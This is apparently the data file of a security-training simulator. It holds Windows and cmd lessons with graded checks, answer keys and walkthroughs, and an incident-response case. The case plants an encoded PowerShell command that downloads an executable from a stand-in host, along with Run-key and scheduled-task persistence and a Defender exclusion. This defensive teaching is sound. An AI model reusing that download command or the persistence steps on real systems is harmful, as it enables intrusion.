<p>For companies, Microsoft and the Center for Internet Security publish long lists of recommended settings, called <strong>baselines</strong> and <strong>benchmarks</strong>.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_execution_policies" target="_blank" rel="noopener noreferrer">About execution policies</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows/security/operating-system-security/data-protection/bitlocker/" target="_blank" rel="noopener noreferrer">BitLocker overview</a></li>
<li><a href="https://learn.microsoft.com/en-us/windows/security/operating-system-security/device-management/windows-security-configuration-framework/windows-security-baselines" target="_blank" rel="noopener noreferrer">Windows security baselines</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"eicar",title:"The virus that is not one",story:"How do you test a virus scanner without a virus? Since the 1990s, there is a text of 68 characters that every scanner has agreed to treat as malware. It is a real little program, and all it does is print a line with its own name.",clue:"Write the name of the harmless test virus into a file. It has five letters and starts with E.",when:"tried(/eicar/i)",link:["The EICAR test file","https://en.wikipedia.org/wiki/EICAR_test_file"],clueHtml:"Write the name of the harmless test virus into a file. It has five letters and starts with E."},{id:"bitlockerpizza",title:"7,002 bitcoins behind a password",story:"The programmer Stefan Thomas got 7,002 bitcoins for a video in 2011. The key is on an encrypted stick, and he lost the note with the password. The stick allows ten attempts. In 2021 he had two left, and the coins were worth 220 million dollars.",clue:"Ask `Get-BitLockerVolume` about the key protectors after you have encrypted the drive.",when:"tried(/keyprotector/i) && encrypted(C)",link:["The man with two attempts left","https://en.wikipedia.org/wiki/Stefan_Thomas"],clueHtml:"Ask <code>Get-BitLockerVolume</code> about the key protectors after you have encrypted the drive."},{id:"mcafeevideo",title:"How to uninstall an antivirus",story:"John McAfee founded one of the first antivirus companies, and left it in 1994. For years, people wrote to him asking how to get rid of the program. In 2013 he answered with a video. It has explosions, and it is not a tutorial.",clue:"Try to uninstall Defender with one command. Remove, delete, uninstall: any of them.",when:"tried(/(uninstall|remove|delete).*(defender|windefend|antivirus)/i)",link:["John McAfee","https://en.wikipedia.org/wiki/John_McAfee"],clueHtml:"Try to uninstall Defender with one command. Remove, delete, uninstall: any of them."}]},{schema_version:1,id:"13-command-prompt",title:"The old Command Prompt",summary:"It is older than Windows, and it is still everywhere. Learn enough cmd to work on any Windows, read old scripts and write a small one.",track:"core",difficulty:"beginner",estimated_minutes:45,tags:["windows","cmd","batch","findstr"],objectives:["Work with files in cmd","Use variables pipes and redirection","Read and write a batch file","Know the classic programs every tester uses"],standards:{mitre_attack:["T1059.003","T1087.001","T1057"],nist:["NICE K0060"]},lesson:"lesson.md",desktop:{machine:"win",term:"cmd",apps:["cmd","editor","files","guide"],open:["cmd"],files:[{path:"C:\\Users\\mary\\Documents\\.keys",attr:"H",content:`Key box in the office: 4711 is the old code
`,age:60},{path:"C:\\Users\\mary\\Documents\\ship1.lst",content:`MV Solveig
`,age:5},{path:"C:\\Users\\mary\\Documents\\ship2.lst",content:`MV Aurelia
`,age:5},{path:"C:\\Users\\mary\\Documents\\ship3.lst",content:`MV Corvina
`,age:5},{path:"C:\\Users\\mary\\Documents\\Notes",dir:!0,age:30},{path:"C:\\Users\\mary\\Documents\\Notes\\router.txt",content:`Router in the north gate
user: gate
password: (ask Paige, it is no longer written here)
`,age:30},{path:"C:\\Users\\mary\\Documents\\Notes\\printer.txt",content:`Printer on the 2nd floor
Paper is in the cupboard
`,age:30},{path:"C:\\Scripts\\logon.cmd",content:`@echo off
rem Runs when somebody signs in
set SERVER=files01
net use S: \\\\%SERVER%\\share
if not exist C:\\Temp mkdir C:\\Temp
echo %DATE% %USERNAME% >> C:\\Temp\\logon.log
`,age:400}]},checks:[{id:"dir",title:"Go to `Documents` and list **all** files, also the hidden ones. Which one is hidden?",type:"answer_submitted",prompt:"File name",accept:[".keys","keys"],see:{t:"Files",id:"s-files"},near:[{k:"cmd",re:"^(ls|get-childitem)",fl:"i",html:"This is the old Command Prompt. Here the command is <code>dir</code>."},{k:"cmd",re:"^dir -a",fl:"i",html:"Options begin with a slash here: <code>dir /a</code>."},{k:"ans",v:"desktop.ini",html:"Not here. Try <code>dir /a:h</code> in Documents."}],hints:["<code>cd Documents</code>, then <code>dir</code> with the option for all files.","<code>dir /a</code> shows everything, <code>dir /a:h</code> only the hidden ones.","The hidden file is called <strong>.keys</strong>."],learnHtml:"This is <code>cmd</code>, the Command Prompt. No objects, no verbs, only short words. Options begin with a slash. <code>dir</code> lists a folder, and leaves out hidden files.",answer:{v:".keys"},titleHtml:"Go to <code>Documents</code> and list <strong>all</strong> files, also the hidden ones. Which one is hidden?"},{id:"type",title:"Show the text of `ship-list.txt`",type:"simulated_state",condition:"read(/C/Users/mary/Documents/ship-list.txt)",see:{t:"Files",id:"s-files"},near:[{k:"cmd",re:"^(cat|gc|get-content)",fl:"i",html:"Here it is called <code>type</code>."}],hints:["The command is <code>type</code>, followed by the file.","In Documents: <code>type ship-list.txt</code>"],learnHtml:"What is <code>cat</code> in Linux and <code>Get-Content</code> in PowerShell is called <code>type</code> here.",answer:{cmds:["cd C:\\Users\\mary\\Documents","type ship-list.txt"]},titleHtml:"Show the text of <code>ship-list.txt</code>"},{id:"find",title:"In which file below `Documents` does the word `password` appear?",detail:"`findstr` can search subfolders.",type:"answer_submitted",prompt:"File name",accept:["router.txt","notes\\router.txt","Documents\\Notes\\router.txt","C:\\Users\\mary\\Documents\\Notes\\router.txt"],see:{t:"Search",id:"s-search"},near:[{k:"cmd",re:"^findstr (?!.*\\/s).*password",fl:"i",html:"That looks only into this folder. Add <code>/s</code> for the subfolders."},{k:"cmd",re:"^find ",fl:"i",html:"<code>find</code> cannot look into subfolders. Use <code>findstr /s /i /m password *.txt</code>."}],hints:["You need three options: subfolders, ignore large letters, only names.","<code>findstr /s /i /m password *.txt</code>","It is <strong>router.txt</strong> in the folder Notes. Luckily, the password itself is gone."],learnHtml:"<code>findstr</code> is the grep of Windows. With <code>/s</code> it looks into all subfolders, with <code>/m</code> it shows only the names of the files. Testers search for passwords like this. Do it yourself, before somebody else does.",answer:{v:"router.txt"},titleHtml:"In which file below <code>Documents</code> does the word <code>password</code> appear?",detailHtml:"<code>findstr</code> can search subfolders."},{id:"ren",title:"Rename all three `.lst` files to `.txt`, with one command",type:"simulated_state",condition:"wexists(C:\\Users\\mary\\Documents\\ship1.txt) && wexists(C:\\Users\\mary\\Documents\\ship2.txt) && wexists(C:\\Users\\mary\\Documents\\ship3.txt)",see:{t:"Files",id:"s-files"},near:[{k:"cmd",re:"^(move|copy) \\*\\.lst",fl:"i",html:"<code>move</code> does not know patterns for the new name. Use <code>ren *.lst *.txt</code>."}],hints:["The old pattern first, then the new one.","<code>ren *.lst *.txt</code>"],learnHtml:"<code>ren</code> can do something that <code>mv</code> cannot: rename many files with a pattern. The star keeps the part of the name.",answer:{cmds:["ren *.lst *.txt"]},titleHtml:"Rename all three <code>.lst</code> files to <code>.txt</code>, with one command"},{id:"red",title:"Save the list of all processes in a file called `procs.txt`",type:"simulated_state",condition:"wLike(C:\\Users\\mary\\Documents\\procs.txt, /svchost\\.exe/) || wLike(C:\\Users\\mary\\procs.txt, /svchost\\.exe/)",see:{t:"Connect commands",id:"s-connect-commands"},near:[{k:"cmd",re:"^get-process",fl:"i",html:"That is PowerShell. In cmd the command is <code>tasklist</code>."}],hints:["The command, then <code>&gt;</code>, then the name of the file.","<code>tasklist &gt; procs.txt</code>"],learnHtml:"With <code>&gt;</code> the output of a command goes into a file. <code>tasklist</code> is the classic list of processes.",answer:{cmds:["tasklist > procs.txt"]},titleHtml:"Save the list of all processes in a file called <code>procs.txt</code>"},{id:"pipe",title:"How many lines with `browser.exe` are in that list?",detail:"Count them with `find /c`.",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"Search",id:"s-search"},near:[{k:"cmd",re:'^find [^"]*browser',fl:"i",html:"<code>find</code> insists on quotes: <code>find /c &quot;browser.exe&quot; procs.txt</code>."},{k:"ans",v:"0",html:"Then the text did not match. Write it exactly like this: &quot;browser.exe&quot;."}],hints:["<code>find /c &quot;browser.exe&quot; procs.txt</code>","Or directly: <code>tasklist | find /c &quot;browser.exe&quot;</code>.","There are <strong>3</strong>."],learnHtml:"<code>find</code> looks for a text, and <code>/c</code> counts the lines. The text must be in quotes. You can give it the file, or send it the output with a pipe.",answer:{v:"3"},titleHtml:"How many lines with <code>browser.exe</code> are in that list?",detailHtml:"Count them with <code>find /c</code>."},{id:"var",title:"Print the variables `%COMPUTERNAME%` and `%USERNAME%` in one line",type:"simulated_state",condition:"typed(/^@?echo (?=.*%computername%)(?=.*%username%)/i)",see:{t:"Variables",id:"s-variables"},near:[{k:"cmd",re:"^echo \\$",fl:"i",html:"That is for Linux and PowerShell. Here: <code>echo %USERNAME%</code>."}],hints:["<code>echo</code> prints a text and replaces the variables in it.","<code>echo %COMPUTERNAME% %USERNAME%</code>"],learnHtml:"Variables stand between percent signs. Windows fills in many of them by itself.",answer:{cmds:["echo %COMPUTERNAME% %USERNAME%"]},titleHtml:"Print the variables <code>%COMPUTERNAME%</code> and <code>%USERNAME%</code> in one line"},{id:"script",title:"Read `C:\\Scripts\\logon.cmd`. Which server does it connect to?",type:"answer_submitted",prompt:"Server",accept:["files01","\\\\files01","\\\\files01\\share"],see:{t:"Batch files",id:"s-batch-files"},near:[{k:"ans",v:"%server%",html:"That is the variable. Which value does it get, one line higher?"},{k:"ans",v:"s:",html:"That is the letter of the drive. Which server is behind it?"}],hints:["<code>type C:\\Scripts\\logon.cmd</code>","The line with <code>set</code> gives a variable its value. The next line uses it.","It connects to <strong>files01</strong>."],learnHtml:"A <strong>batch file</strong> is a list of commands in a text file. Many companies still have one that runs at each sign-in. Before you run a script, read it.",answer:{v:"files01"},titleHtml:"Read <code>C:\\Scripts\\logon.cmd</code>. Which server does it connect to?"},{id:"log",title:"Run that script. It writes a line into a log. Show the log",type:"simulated_state",condition:"script == /C/Scripts/logon.cmd && read(/C/Temp/logon.log)",see:{t:"Batch files",id:"s-batch-files"},near:[{k:"if",cond:"script == /C/Scripts/logon.cmd",html:"It has run. The line is in <code>C:\\Temp\\logon.log</code>. Show it with <code>type</code>."}],hints:["Type the full path: <code>C:\\Scripts\\logon.cmd</code>.","Then show the log: <code>type C:\\Temp\\logon.log</code>."],learnHtml:"You have read it, it is harmless: it connects a drive, makes a folder if it is missing, and writes a line. You start a batch file with its name.",answer:{cmds:["C:\\Scripts\\logon.cmd","type C:\\Temp\\logon.log"]},titleHtml:"Run that script. It writes a line into a log. Show the log"},{id:"who",title:"Who is an administrator here? Ask with `net localgroup`",type:"simulated_state",condition:"net-group == Administrators",see:{t:"The classic programs",id:"s-the-classic-programs"},near:[{k:"cmd",re:"^net user\\s*$",fl:"i",html:"Those are all users. You want the members of a group: <code>net localgroup Administrators</code>."}],hints:["<code>net localgroup</code> lists the groups. Add the name of one.","<code>net localgroup Administrators</code>"],learnHtml:"<code>net</code> is older than most people who use it. It shows users, groups, shares and services, on every Windows. This is why it is in every attack report.",answer:{cmds:["net localgroup Administrators"]},titleHtml:"Who is an administrator here? Ask with <code>net localgroup</code>"},{id:"for",title:"Use a loop to make the folders `week1` to `week4`",type:"simulated_state",condition:"typed(/^for .* do /i) && (isdir(/C/Users/mary/Documents/week1) || isdir(/C/Users/mary/week1)) && (isdir(/C/Users/mary/Documents/week4) || isdir(/C/Users/mary/week4))",see:{t:"Batch files",id:"s-batch-files"},near:[{k:"cmd",re:"^for i in",fl:"i",html:"That is Linux. Here the variable needs a percent sign: <code>for %i in (...) do ...</code>."},{k:"cmd",re:"^for .*%%",fl:"i",html:"Two percent signs are for batch files. When you type it by hand, use one."}],hints:["The form is <code>for %i in (a b c) do command</code>.","<code>for %i in (1 2 3 4) do mkdir week%i</code>"],learnHtml:"<code>for</code> repeats a command for each word in the brackets. The variable is one letter with a percent sign. In a batch file you would need two of them.",answer:{cmds:["for %i in (1 2 3 4) do mkdir week%i"]},titleHtml:"Use a loop to make the folders <code>week1</code> to <code>week4</code>"},{id:"own",title:"Write your own batch file `C:\\Scripts\\hello.cmd` that prints `Hello`, and the name it gets as its first argument. Run it with your name",type:"simulated_state",condition:"script == /C/Scripts/hello.cmd && wLike(C:\\Scripts\\hello.cmd, /%~?1/)",see:{t:"Batch files",id:"s-batch-files"},near:[{k:"if",cond:"wexists(C:\\Scripts\\hello.cmd) && !script == /C/Scripts/hello.cmd",html:"The file is there. Run it with a name: <code>C:\\Scripts\\hello.cmd Mary</code>."},{k:"if",cond:"script == /C/Scripts/hello.cmd",html:"It runs, but it does not use the name yet. <code>%1</code> is the first argument."}],hints:["The file needs one or two lines: <code>@echo off</code> and <code>echo Hello %1</code>.","In one step: <code>echo @echo Hello %1 &gt; C:\\Scripts\\hello.cmd</code>. Then run it: <code>C:\\Scripts\\hello.cmd Mary</code>."],learnHtml:"Now your own. <code>%1</code> stands for the first word that comes after the name of the script. You can write the file with the editor, or with <code>echo</code> and <code>&gt;</code>.",answer:{cmds:["echo @echo Hello %1 > C:\\Scripts\\hello.cmd","C:\\Scripts\\hello.cmd Mary"]},titleHtml:"Write your own batch file <code>C:\\Scripts\\hello.cmd</code> that prints <code>Hello</code>, and the name it gets as its first argument. Run it with your name"}],flags:[],quiz:[{id:"q1",prompt:"How do you write a variable in cmd?",options:["`@NAME`","`%NAME%`","`$NAME`","`{NAME}`"],correct:1,explanation:"Percent signs around the name. In PowerShell the same thing is `$env:NAME`.",promptHtml:"How do you write a variable in cmd?",optionsHtml:["<code>@NAME</code>","<code>%NAME%</code>","<code>$NAME</code>","<code>{NAME}</code>"],explHtml:"Percent signs around the name. In PowerShell the same thing is <code>$env:NAME</code>."},{id:"q2",prompt:"What is `%1` in a batch file?",options:["The first line","The first argument that was given","One percent","An error"],correct:1,explanation:"`%0` is the script itself, `%1` the first argument, `%*` all of them.",promptHtml:"What is <code>%1</code> in a batch file?",optionsHtml:["The first line","The first argument that was given","One percent","An error"],explHtml:"<code>%0</code> is the script itself, <code>%1</code> the first argument, <code>%*</code> all of them."},{id:"q3",prompt:"What does `&&` do between two commands?",options:["Joins the output","Runs the second one only if the first one worked","Runs both at the same time","Runs the second one only after an error"],correct:1,explanation:"`&` runs the second one in any case, `||` only after an error.",promptHtml:"What does <code>&amp;&amp;</code> do between two commands?",optionsHtml:["Joins the output","Runs the second one only if the first one worked","Runs both at the same time","Runs the second one only after an error"],explHtml:"<code>&amp;</code> runs the second one in any case, <code>||</code> only after an error."},{id:"q4",prompt:"Why is it worth learning cmd today?",options:["It is the fastest shell","PowerShell will be removed","Old scripts, repair consoles and many attack reports use it","It is needed for Linux"],correct:2,explanation:"And sometimes it is the only thing that works, for example when Windows does not start any more.",promptHtml:"Why is it worth learning cmd today?",optionsHtml:["It is the fastest shell","PowerShell will be removed","Old scripts, repair consoles and many attack reports use it","It is needed for Linux"],explHtml:"And sometimes it is the only thing that works, for example when Windows does not start any more."},{id:"q5",prompt:"What does the `@` in `@echo off` do?",options:["It hides this one line itself","It switches the sound off","It sends a mail","It asks for administrator rights"],correct:0,explanation:"`echo off` stops showing each command before it runs. The @ does the same for this first line.",promptHtml:"What does the <code>@</code> in <code>@echo off</code> do?",optionsHtml:["It hides this one line itself","It switches the sound off","It sends a mail","It asks for administrator rights"],explHtml:"<code>echo off</code> stops showing each command before it runs. The @ does the same for this first line."}],groups:[{title:"Files, the old way",checks:["dir","type","find","ren"]},{title:"Connect them",checks:["red","pipe","var"]},{title:"Batch files",checks:["script","log","who","for","own"]}],walk:`<ol>
<li><code>cd Documents</code>, <code>dir /a</code>: .keys</li>
<li><code>type ship-list.txt</code></li>
<li><code>findstr /s /i /m password *.txt</code>: Notes\\router.txt</li>
<li><code>ren *.lst *.txt</code></li>
<li><code>tasklist &gt; procs.txt</code></li>
<li><code>find /c &quot;browser.exe&quot; procs.txt</code>: 3</li>
<li><code>echo %COMPUTERNAME% %USERNAME%</code></li>
<li><code>type C:\\Scripts\\logon.cmd</code>: files01</li>
<li><code>C:\\Scripts\\logon.cmd</code>, <code>type C:\\Temp\\logon.log</code></li>
<li><code>net localgroup Administrators</code></li>
<li><code>for %i in (1 2 3 4) do mkdir week%i</code></li>
<li><code>echo @echo Hello %1 &gt; C:\\Scripts\\hello.cmd</code>, <code>C:\\Scripts\\hello.cmd Mary</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How cmd differs from PowerShell and Linux</li>
<li>The commands you need on any Windows</li>
<li>How to read and write a batch file</li>
<li>Which classic programs everybody in security knows</li>
</ul>
<h2 id="s-why-learn-it">Why learn it?</h2>
<p><code>cmd.exe</code> goes back to MS-DOS from 1981. It is slow to change, and that is its strength: what you learn here works on a Windows from 2003 and on one from today. Old scripts use it, the repair console uses it, and attackers use it.</p>
<pre><code>C:\\Users\\mary&gt;
</code></pre>
<p>There is no <code>PS</code> in front. That is how you know where you are.</p>
<h2 id="s-files">Files</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
<th>Linux</th>
</tr>
</thead>
<tbody><tr>
<td><code>dir</code></td>
<td>List</td>
<td><code>ls</code></td>
</tr>
<tr>
<td><code>dir /a</code></td>
<td>Also hidden files</td>
<td><code>ls -a</code></td>
</tr>
<tr>
<td><code>dir /b /s *.txt</code></td>
<td>Only names, with subfolders</td>
<td><code>find</code></td>
</tr>
<tr>
<td><code>cd folder</code>, <code>cd ..</code></td>
<td>Move</td>
<td><code>cd</code></td>
</tr>
<tr>
<td><code>cd /d D:\\Data</code></td>
<td>Move to another drive, too</td>
<td></td>
</tr>
<tr>
<td><code>type file</code></td>
<td>Show a text</td>
<td><code>cat</code></td>
</tr>
<tr>
<td><code>more file</code></td>
<td>Show it page by page</td>
<td><code>less</code></td>
</tr>
<tr>
<td><code>copy a b</code></td>
<td>Copy</td>
<td><code>cp</code></td>
</tr>
<tr>
<td><code>move a b</code></td>
<td>Move</td>
<td><code>mv</code></td>
</tr>
<tr>
<td><code>ren *.txt *.bak</code></td>
<td>Rename, also many at once</td>
<td></td>
</tr>
<tr>
<td><code>del file</code></td>
<td>Delete</td>
<td><code>rm</code></td>
</tr>
<tr>
<td><code>md</code>, <code>rd /s /q</code></td>
<td>Make a folder, remove one with everything in it</td>
<td><code>mkdir</code>, <code>rm -r</code></td>
</tr>
<tr>
<td><code>cls</code></td>
<td>Clear the screen</td>
<td><code>clear</code></td>
</tr>
</tbody></table></div>
<p>Options start with a slash. <code>command /?</code> shows the help. Large and small letters are the same.</p>
<h2 id="s-search">Search</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>find &quot;text&quot; file</code></td>
<td>Lines with this text. The quotes are needed</td>
</tr>
<tr>
<td><code>find /c &quot;text&quot;</code></td>
<td>Only count</td>
</tr>
<tr>
<td><code>findstr /i word file</code></td>
<td>Ignore large and small letters</td>
</tr>
<tr>
<td><code>findstr /s /i /m password *.txt</code></td>
<td>All subfolders, show only the names of the files</td>
</tr>
</tbody></table></div>
<h2 id="s-connect-commands">Connect commands</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Sign</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>&gt;</code></td>
<td>Output into a file, new</td>
</tr>
<tr>
<td><code>&gt;&gt;</code></td>
<td>Output to the end of a file</td>
</tr>
<tr>
<td><code>2&gt;nul</code></td>
<td>Throw errors away. <code>nul</code> is the black hole</td>
</tr>
<tr>
<td><code>|</code></td>
<td>Output to the next command, as text</td>
</tr>
<tr>
<td><code>a &amp; b</code></td>
<td>First a, then b</td>
</tr>
<tr>
<td><code>a &amp;&amp; b</code></td>
<td>b only if a worked</td>
</tr>
<tr>
<td><code>a || b</code></td>
<td>b only if a failed</td>
</tr>
</tbody></table></div>
<h2 id="s-variables">Variables</h2>
<pre><code>set SHIP=Solveig
echo The ship is %SHIP%
</code></pre>
<p>There must be <strong>no spaces</strong> around the equals sign.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Variable</th>
<th>Holds</th>
</tr>
</thead>
<tbody><tr>
<td><code>%USERNAME%</code>, <code>%COMPUTERNAME%</code></td>
<td>You and the computer</td>
</tr>
<tr>
<td><code>%USERPROFILE%</code></td>
<td>Your folder</td>
</tr>
<tr>
<td><code>%PATH%</code></td>
<td>Where programs are searched</td>
</tr>
<tr>
<td><code>%TEMP%</code></td>
<td>The folder for temporary files</td>
</tr>
<tr>
<td><code>%DATE%</code>, <code>%TIME%</code></td>
<td>Now</td>
</tr>
<tr>
<td><code>%ERRORLEVEL%</code></td>
<td>0 if the last command worked</td>
</tr>
</tbody></table></div>
<p><code>setx</code> stores a variable for good. New windows will know it.</p>
<h2 id="s-batch-files">Batch files</h2>
<p>A <strong>batch file</strong> is a text with commands, ending with <code>.cmd</code> or <code>.bat</code>.</p>
<pre><code>@echo off
rem This line is a comment
set NAME=%1
if &quot;%NAME%&quot;==&quot;&quot; (
  echo Please give a name
  exit /b 1
)
echo Hello %NAME%
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Part</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>@echo off</code></td>
<td>Do not show each command before it runs</td>
</tr>
<tr>
<td><code>rem</code> or <code>::</code></td>
<td>A comment</td>
</tr>
<tr>
<td><code>%1</code>, <code>%2</code>, <code>%*</code></td>
<td>The arguments: first, second, all</td>
</tr>
<tr>
<td><code>if exist file command</code></td>
<td>Only if the file is there</td>
</tr>
<tr>
<td><code>if not exist folder mkdir folder</code></td>
<td>Only if it is missing</td>
</tr>
<tr>
<td><code>goto end</code> and <code>:end</code></td>
<td>Jump</td>
</tr>
<tr>
<td><code>exit /b 1</code></td>
<td>Leave with an error number</td>
</tr>
</tbody></table></div>
<p>Write one with the editor, or with <code>echo ... &gt; file</code>. In front of a percent sign or a <code>&gt;</code> that you mean literally, put <code>^</code>.</p>
<p>A loop looks like this:</p>
<pre><code>for %i in (1 2 3) do mkdir week%i
for /l %i in (1,1,10) do echo %i
for %f in (*.txt) do type %f
</code></pre>
<p><strong>In a batch file, write two percent signs</strong>: <code>%%i</code>. <code>/l</code> counts: start, step, end.</p>
<h2 id="s-the-classic-programs">The classic programs</h2>
<p>Testers and attackers type these first on a new computer, so defenders know them, too:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Tells you</th>
</tr>
</thead>
<tbody><tr>
<td><code>whoami /all</code></td>
<td>Who am I, with which rights?</td>
</tr>
<tr>
<td><code>hostname</code>, <code>systeminfo</code></td>
<td>Which computer is this, which updates are missing?</td>
</tr>
<tr>
<td><code>net user</code>, <code>net localgroup Administrators</code></td>
<td>Who is here, who is powerful?</td>
</tr>
<tr>
<td><code>net share</code>, <code>net use</code></td>
<td>Shares</td>
</tr>
<tr>
<td><code>ipconfig /all</code>, <code>arp -a</code>, <code>route print</code></td>
<td>The network</td>
</tr>
<tr>
<td><code>netstat -ano</code></td>
<td>Connections and open ports</td>
</tr>
<tr>
<td><code>tasklist /svc</code></td>
<td>Processes and services</td>
</tr>
<tr>
<td><code>schtasks /query /fo list /v</code></td>
<td>Scheduled tasks</td>
</tr>
<tr>
<td><code>where name</code></td>
<td>Where is this program?</td>
</tr>
</tbody></table></div>
<p>Several of them within a minute, by an account that never does this, is a good alarm.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/windows-commands" target="_blank" rel="noopener noreferrer">Windows commands from A to Z</a></li>
<li><a href="https://attack.mitre.org/techniques/T1059/003/" target="_blank" rel="noopener noreferrer">MITRE ATT&amp;CK: Windows Command Shell</a></li>
</ul>
`,module:"04-windows-101",rabbits:[{id:"dosprice",title:"The deal of the century",story:"In 1981, IBM needed a system for its new PC. Microsoft had none. It bought one called QDOS, the Quick and Dirty Operating System, for about 75,000 dollars, and never told the seller who the customer was.",clue:"Ask cmd for its version, the way people did with MS-DOS. Three letters.",when:"typed(/^ver\\s*$/i)",link:["The history of MS-DOS","https://en.wikipedia.org/wiki/MS-DOS"],clueHtml:"Ask cmd for its version, the way people did with MS-DOS. Three letters."},{id:"formatc",title:"format c:",story:"In the 1990s, this was the joke answer to every question about computers: type format c: and everything will be fine. It erases the whole disk. Some people did it. Windows has refused to format its own drive for a long time now.",clue:"The old joke from the 1990s: format your C drive.",when:"tried(/^format +c:/i)",link:["The command","https://en.wikipedia.org/wiki/Format_(command)"],clueHtml:"The old joke from the 1990s: format your C drive."},{id:"abortretry",title:"Abort, Retry, Fail?",story:"When no disk was in the drive, MS-DOS asked: Abort, Retry, Fail? Nobody knew the difference between Abort and Fail. A magazine used the question as the name of its column with funny errors, and it became a poem, after Edgar Allan Poe.",clue:"Go to drive A:, as people did with their floppy disks.",when:"tried(/^(cd +(\\/d +)?)?a:\\\\?\\s*$/i)",link:["The question","https://en.wikipedia.org/wiki/Abort,_Retry,_Fail%3F"],clueHtml:"Go to drive A:, as people did with their floppy disks."}]},{schema_version:1,id:"14-break-in",title:"Case file: break-in on WS-12",summary:"This morning, Mary opened an invoice. Find out what happened after that click, stop it, clean up, and write the report.",track:"core",difficulty:"advanced",estimated_minutes:60,tags:["windows","incident response","forensics","powershell"],objectives:["Rebuild an attack from logs processes and files","Stop an attacker in the right order","Remove every way back in","Write a report that others can use"],standards:{mitre_attack:["T1566.001","T1204.002","T1059.001","T1547.001","T1053.005","T1136.001","T1562.001","T1041"],nist:["SP 800-61"]},lesson:"lesson.md",desktop:{machine:"win",term:"psadmin",apps:["psadmin","powershell","eventvwr","taskmgr","winsec","report","files","guide"],open:["powershell"],notify:{title:"Mary Oakley",body:"Good morning! I opened an invoice before eight, and a black window flashed. Since then the laptop is slow. Can you have a look?",icon:"report"},policy:{audit:{"Process Creation":"Success","Other Object Access Events":"Success"}},defender:{rt:!0,tamper:!1,exc:["C:\\Users\\Public"]},users:{svc_backup:{full:"",pw:"x",set:"79m",last:"70m",desc:""}},groups:{Administrators:{members:["svc_backup"]}},files:[{path:"C:\\Users\\mary\\Downloads\\invoice-7731.docm",binary:!0,content:"PK lab sample, harmless",zone:"https://invoices.example/7731",at:"2026-11-18T07:48:12"},{path:"C:\\Users\\Public\\winhost.exe",exe:97,strings:["SHELLSCHOOL-TEST-THREAT:Backdoor:Win32/LabHost.A","harmless lab sample"],owner:"mary",at:"2026-11-18T07:52:44"},{path:"C:\\Users\\Public\\d.zip",binary:!0,content:"PK budget-2026.csv meeting-notes.txt",owner:"mary",at:"2026-11-18T08:09:51"}],registry:{"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run":{WinHost:"C:\\Users\\Public\\winhost.exe"}},tasks:[{name:"Tide Sync Helper",exe:"C:\\Users\\Public\\winhost.exe",args:"--check",user:"SYSTEM",level:"Highest",author:"WS-12\\mary",trig:[{type:"Once",rep:15}],made:"80m",last:"9m"}],procs:[{pid:6244,ppid:6120,name:"winhost.exe",path:"C:\\Users\\Public\\winhost.exe",cmd:"C:\\Users\\Public\\winhost.exe",rss:22100,cpu:6,tcpu:214,since:"81m"}],net:{conns:[{laddr:"10.20.4.112",lport:50771,raddr:"203.0.113.50",rport:443,state:"Established",pid:6244}],hosts:{"203.0.113.50":{name:"unknown",ports:[80,443],far:!0}}},events:[{id:4688,at:"2026-11-18T07:52:30",data:{SubjectUserName:"mary",NewProcessName:"C:\\Program Files\\DocWriter\\docwriter.exe",ParentProcessName:"C:\\Windows\\explorer.exe",CommandLine:"docwriter.exe C:\\Users\\mary\\Downloads\\invoice-7731.docm"}},{id:4688,at:"2026-11-18T07:52:41",data:{SubjectUserName:"mary",NewProcessName:"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",ParentProcessName:"C:\\Program Files\\DocWriter\\docwriter.exe",CommandLine:"powershell.exe -w hidden -enc aQB3AHIAIABoAHQAdABwADoALwAvADIAMAAzAC4AMAAuADEAMQAzAC4ANQAwAC8AaQBuAHYAIAAtAE8AdQB0AEYAaQBsAGUAIABDADoAXABVAHMAZQByAHMAXABQAHUAYgBsAGkAYwBcAHcAaQBuAGgAbwBzAHQALgBlAHgAZQA="}},{id:4688,at:"2026-11-18T07:52:47",data:{SubjectUserName:"mary",NewProcessName:"C:\\Users\\Public\\winhost.exe",ParentProcessName:"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",CommandLine:"C:\\Users\\Public\\winhost.exe"}},{id:4698,at:"2026-11-18T07:54:02",data:{SubjectUserName:"mary",TaskName:"\\Tide Sync Helper",TaskContent:"C:\\Users\\Public\\winhost.exe --check"}},{log:"Microsoft-Windows-Windows Defender/Operational",id:5007,prov:"Microsoft-Windows-Windows Defender",at:"2026-11-18T07:54:30",msg:`Microsoft Defender Antivirus Configuration has changed.
